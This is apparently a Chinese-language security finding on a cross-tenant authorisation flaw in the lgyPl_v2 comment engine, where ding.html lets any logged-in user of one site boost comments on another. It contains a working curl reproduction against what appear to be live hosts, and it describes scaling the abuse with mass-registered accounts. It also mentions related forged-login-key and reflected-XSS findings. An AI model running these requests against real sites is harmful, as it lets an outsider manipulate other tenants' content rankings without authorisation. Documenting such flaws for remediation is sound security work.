# lgyPl_v2 /com/ding.html 跨租户顶帖（缺 plid 归属与存在性校验）

## 原理

站群共用的 lgyPl_v2 评论引擎把“登录态”当作唯一门禁：`ding.html` 只取参数 `k` 去查会话，然后无条件
`UPDATE ... SET top = top + 1 WHERE id = <plid>`。更新语句里没有 `site_id`/租户条件，也不先
`SELECT` 校验 plid 是否存在。于是 `k` 属于哪个站点对写入目标毫无约束。

同类证据：`record.html` 的 `id` 参数本身就是“评论池 = 站点 id”，且返回体里带 `fromSiteName`
——说明服务端完全知道归属，只是 `ding` 没用。

## 前提

- iPhone UA（`Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1`），桌面 UA 一律 403。
- 任意一个租户的 role=0 普通账号（含站群自带开放注册 `reg.html` 自注册）。
- 一个他租户的真实 plid（从 `record.html?id=<他站 site_id>` 抓，配合 `fromSiteName` 确认）。

## 复现（实测流程）

```bash
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1'
C1='https://com1.<hash>.com/com'   # 从落地页 HTML grep 评论脚本得到
C2='https://com2.<hash>.com/com'

# 1 取证：目标评论属他站，初始 top=0
curl -s -G "$C1/record.html" -A "$UA" --data-urlencode 'callback=?' --data-urlencode 'id=88' --data-urlencode 'page=1'
#  -> {"id":34045244,...,"top":0,...,"fromSiteName":"澳门49官网论坛",...}

# 2 用本站 site_id=320 的低权账号取 k（role=0）
curl -s -X POST "$C2/login.html" -A "$UA" \
  --data-urlencode 'account=<账号>' --data-urlencode 'pwd=<口令>' --data-urlencode 'site_id=320'
#  -> {"msg":"success","code":0,"data":{"key":"<KEY>"}}
curl -s -G "$C2/state.html" -A "$UA" --data-urlencode 'ck=<KEY>' --data-urlencode 'id=320'
#  -> {"username":"...","role":0,"islogin":1}

# 3 跨站顶帖
curl -s -X POST "$C1/ding.html" -A "$UA" \
  --data-urlencode 'plid=34045244' \
  --data-urlencode 'k=<KEY>' \
  --data-urlencode 'classid=0'
#  -> jsonpReturn({"msg":"谢谢您的支持","code":0,"data":""})

# 4 回读 top：0 -> 1，t+12s / t+24s 仍为 1
curl -s -G "$C1/record.html" -A "$UA" --data-urlencode 'callback=?' --data-urlencode 'id=88' --data-urlencode 'page=1'
```

## 判据

| 观测 | 结论 |
|---|---|
| `code:0` + 回读 top 递增且 10~30s 后仍保持 | 跨租户写入成立 |
| 同 key 再顶同一 plid → `code:1` | 仅 per-user 去重，无站点边界 |
| 不带 k / k 无效 → `code:1` + `会员限定，麻烦请先登录或注册账户` | k 是唯一门禁 |
| `state.html` 同 key 在 id=320 与 id=88 均 `role:0` | key 并未在他站“升级”，是接口不校验归属 |
| 对不存在 plid 仍 `code:0` | 存在性也不校验 |

## 常见失败原因

1. 漏了 iPhone UA → 403（与本漏洞无关，是 WAF/UA 白名单）。
2. 用已顶过的 key 复测 → 恒 `code:1`，误判「不生效」。清 localStorage 或换新 k。
3. `state.html` 用 id=0 或删 id → `islogin:0`，误判账号无效。
4. plid 取自本站评论池 → 能顶但证明不了跨租户，先看 `fromSiteName`。
5. 直接跑 `ding.html` 未带 `classid` 一般也行，但按前端真实请求体带 `classid=0` 最稳。

## 影响

- 跨租户写：站群任一租户的任意注册用户可污染他人评论热度，热榜 `record.html?orderby=hot&get_hot=1` 依赖 top，可强行置前曝光。
- 可规模化：`reg.html` 开放注册 + per-user 去重，多小号轮顶即无限刷；还能对不存在的 plid 预刷。
- 无删除/改内容 → Low；运营高度依赖热榜时可作中低风险叠加。

## 关联条目

- 565 `record.html?id=0` 全平台聚合（取跨租户 plid 的最快来源）
- 568 `login_key` 可离线伪造任意账号 → 无需真口令即可批量造 k
- 567 JSONP callback 反射 XSS（同一后端）